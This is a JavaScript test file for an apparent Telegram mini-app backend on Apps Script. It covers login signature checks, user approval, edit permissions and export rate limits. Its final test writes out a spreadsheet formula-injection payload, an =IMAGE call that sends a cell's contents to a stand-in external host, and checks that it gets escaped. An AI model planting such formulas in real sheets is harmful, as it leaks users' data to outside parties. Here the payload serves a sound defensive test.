const test = require("node:test");
const assert = require("node:assert");
const { loadScripts, plain } = require("./helpers/load");
const { makeSampleGrid } = require("./fixtures/sample-grid");
const { nodeHmac, signFields, encodeFields, makeInitData, userFields, AUTH_DATE } = require("./helpers/telegram");

const ctx = loadScripts(["dates", "parse", "dataset", "settings", "users", "edits", "exports", "auth", "handler"]
  .map((n) => `apps-script/src/${n}.js`));
const eq = (actual, expected) => assert.deepStrictEqual(plain(actual), expected);
const TOKEN = "123456:TEST-token";
const USER = { id: 111, first_name: "Ayşe", last_name: "Yılmaz", username: "ayse" };
const SIGNED = makeInitData(TOKEN, userFields(USER));
const NOW_ISO = "2026-12-01T10:00:00.000Z";

function env(over) {
  return Object.assign({
    botToken: TOKEN, nowSec: AUTH_DATE + 60, nowISO: NOW_ISO, todayISO: "2026-12-01", hmac: nodeHmac,
    usersRows: [[111, "Ayşe Yılmaz", "ayse", true, "", ""]],
    settings: { dataSheetId: "1AbC_d-9xYz0123456789", defaultFeePct: 2.5, targetRpm: 2.5, contact: "@dispatch", ignoreTabs: [] },
    truckFees: {},
    readDataTabs: () => [{ name: "Sheet2", grid: makeSampleGrid() }]
  }, over);
}

test("no bot token is reported before anything else", () => {
  const r = ctx.handleRequest({ initData: SIGNED }, env({ botToken: "" }));
  eq(r.response, { status: "error", code: "NO_TOKEN" });
  eq(r.userWrite, null);
});

test("a tampered or missing initData is refused", () => {
  const tampered = encodeFields(userFields(Object.assign({}, USER, { id: 112 })), signFields(TOKEN, userFields(USER)));
  eq(ctx.handleRequest({ initData: tampered }, env()).response, { status: "error", code: "BAD_INITDATA" });
  eq(ctx.handleRequest({}, env()).response, { status: "error", code: "BAD_INITDATA" });
  eq(ctx.handleRequest(null, env()).response, { status: "error", code: "BAD_INITDATA" });
});

test("an unknown user is added unticked and gets no data", () => {
  let read = false;
  const r = ctx.handleRequest({ initData: SIGNED }, env({ usersRows: [], readDataTabs: () => { read = true; return []; } }));
  eq(r.response, { status: "not_approved", name: "Ayşe Yılmaz", contact: "@dispatch" });
  eq(r.userWrite, { kind: "append", row: ["111", "Ayşe Yılmaz", "ayse", false, NOW_ISO, ""] });
  eq(read, false);
});

test("a pending user, or a full waiting list, gets not_approved and no write", () => {
  const pending = ctx.handleRequest({ initData: SIGNED }, env({ usersRows: [[111, "", "", false, "", ""]] }));
  eq([pending.response.status, pending.userWrite], ["not_approved", null]);
  const waiting = Array.from({ length: 50 }, (_, i) => [i + 1000, "", "", false, "", ""]);
  const full = ctx.handleRequest({ initData: SIGNED }, env({ usersRows: waiting }));
  eq([full.response.status, full.userWrite], ["not_approved", null]);
});

test("an approved user without a data sheet link gets NO_DATA_SHEET", () => {
  const settings = Object.assign({}, env().settings, { dataSheetId: null });
  eq(ctx.handleRequest({ initData: SIGNED }, env({ settings })).response, { status: "error", code: "NO_DATA_SHEET" });
});

test("an approved user whose data sheet can't be opened gets DATA_SHEET_UNREACHABLE", () => {
  const r = ctx.handleRequest({ initData: SIGNED }, env({ readDataTabs: () => { throw new Error("no access"); } }));
  eq(r.response, { status: "error", code: "DATA_SHEET_UNREACHABLE" });
});

test("an approved user gets the dataset and their last-seen is touched", () => {
  const r = ctx.handleRequest({ initData: SIGNED }, env({ truckFees: { "202": 3 } }));
  eq([r.response.status, r.response.loads.length, r.response.generatedAt], ["ok", 13, NOW_ISO]);
  eq(r.response.settings, { targetRpm: 2.5, contact: "@dispatch" });
  eq(r.response.trucks.find((t) => t.id === "202").feePct, 3);
  eq(r.userWrite, { kind: "touch", rowIndex: 0 });
});

const EDITOR = [[111, "Ayşe Yılmaz", "ayse", true, "", "", true]];
const ADD = { initData: SIGNED, action: "edit", op: "add", block: { tab: "Sheet2", headerRow: 5, col: 2 },
  values: { broker: "ZULU", loadNo: "", dates: "", lane: "", dh: "", loaded: "", rate: "1000" } };
function spy(result) {
  const calls = [];
  const fn = (req) => { calls.push(req); return result; };
  fn.calls = calls;
  return fn;
}

test("the ok reply says whether the person can edit", () => {
  eq(ctx.handleRequest({ initData: SIGNED }, env()).response.me, { canEdit: false });
  eq(ctx.handleRequest({ initData: SIGNED }, env({ usersRows: EDITOR })).response.me, { canEdit: true });
});

test("a viewer can't edit", () => {
  const applyEdit = spy({ ok: true });
  eq(ctx.handleRequest(ADD, env({ applyEdit })).response, { status: "error", code: "NOT_ALLOWED" });
  eq(applyEdit.calls.length, 0);
});

test("an editor with bad values gets BAD_VALUES and nothing is written", () => {
  const applyEdit = spy({ ok: true });
  const bad = Object.assign({}, ADD, { values: { broker: "", loadNo: "", dates: "", lane: "", dh: "", loaded: "", rate: "" } });
  eq(ctx.handleRequest(bad, env({ usersRows: EDITOR, applyEdit })).response,
     { status: "error", code: "BAD_VALUES", message: "Fill in Broker or Load #" });
  eq(ctx.handleRequest(Object.assign({}, ADD, { op: "rename" }), env({ usersRows: EDITOR, applyEdit })).response,
     { status: "error", code: "BAD_VALUES", message: "Unknown change" });
  eq(applyEdit.calls.length, 0);
});

test("an editor's refused change comes back as its code", () => {
  eq(ctx.handleRequest(ADD, env({ usersRows: EDITOR, applyEdit: spy({ error: "BLOCK_FULL" }) })).response,
     { status: "error", code: "BLOCK_FULL" });
});

test("an editor's saved change returns fresh data", () => {
  const applyEdit = spy({ ok: true });
  const r = ctx.handleRequest(ADD, env({ usersRows: EDITOR, applyEdit }));
  eq([r.response.status, r.response.saved, r.response.loads.length, r.response.me], ["ok", true, 13, { canEdit: true }]);
  eq(applyEdit.calls[0], { op: "add", ref: null, block: { tab: "Sheet2", headerRow: 5, col: 2 }, expected: null,
    values: { broker: "ZULU", loadNo: "", dates: "", lane: "", dh: null, loaded: null, rate: 1000 }, user: { id: 111, name: "Ayşe Yılmaz" } });
});

test("delete skips the value checks", () => {
  const applyEdit = spy({ ok: true });
  const del = { initData: SIGNED, action: "edit", op: "delete", ref: { tab: "Sheet2", row: 6, col: 2 }, expected: ["a"] };
  eq(ctx.handleRequest(del, env({ usersRows: EDITOR, applyEdit })).response.status, "ok");
  eq(applyEdit.calls[0].values, null);
});

test("an unapproved person can't edit", () => {
  const applyEdit = spy({ ok: true });
  eq(ctx.handleRequest(ADD, env({ usersRows: [[111, "", "", false, "", "", true]], applyEdit })).response.status, "not_approved");
  eq(applyEdit.calls.length, 0);
});

const EXPORT = { initData: SIGNED, action: "export", format: "xlsx", title: "Truck Stats — Everything", fileName: "truck-stats-everything-2026-12-01",
  tables: [{ name: "Loads", columns: [{ label: "Broker", type: "text" }], rows: [["ACME FREIGHT"]] }] };

test("an approved download is sent to the person's own chat", () => {
  const sendExport = spy({ ok: true });
  const r = ctx.handleRequest(EXPORT, env({ sendExport, rateLimit: () => true }));
  eq(r.response, { status: "sent" });
  eq([sendExport.calls[0].chatId, sendExport.calls[0].fileName, sendExport.calls[0].format], [111, "truck-stats-everything-2026-12-01.xlsx", "xlsx"]);
});

test("downloads are rate limited and refuse bad requests before sending", () => {
  const sendExport = spy({ ok: true });
  eq(ctx.handleRequest(EXPORT, env({ sendExport, rateLimit: () => false })).response, { status: "error", code: "TOO_MANY" });
  eq(ctx.handleRequest(Object.assign({}, EXPORT, { format: "doc" }), env({ sendExport, rateLimit: () => true })).response,
     { status: "error", code: "BAD_EXPORT" });
  eq(sendExport.calls.length, 0);
});

test("a person who never started the bot hears how to fix it", () => {
  eq(ctx.handleRequest(EXPORT, env({ sendExport: spy({ error: "BOT_CANT_MESSAGE" }), rateLimit: () => true })).response,
     { status: "error", code: "BOT_CANT_MESSAGE" });
});

test("an unapproved person can't download", () => {
  const sendExport = spy({ ok: true });
  eq(ctx.handleRequest(EXPORT, env({ usersRows: [], sendExport, rateLimit: () => true })).response.status, "not_approved");
  eq(sendExport.calls.length, 0);
});

test("a new person's name can't become a formula in App Users", () => {
  const evil = makeInitData(TOKEN, userFields({ id: 222, first_name: '=IMAGE("https://x.example/?"&B2)', username: "@x" }));
  const r = ctx.handleRequest({ initData: evil }, env({ usersRows: [] }));
  eq(r.response.name, '=IMAGE("https://x.example/?"&B2)');
  eq([r.userWrite.row[1], r.userWrite.row[2]], ["'=IMAGE(\"https://x.example/?\"&B2)", "'@x"]);
});
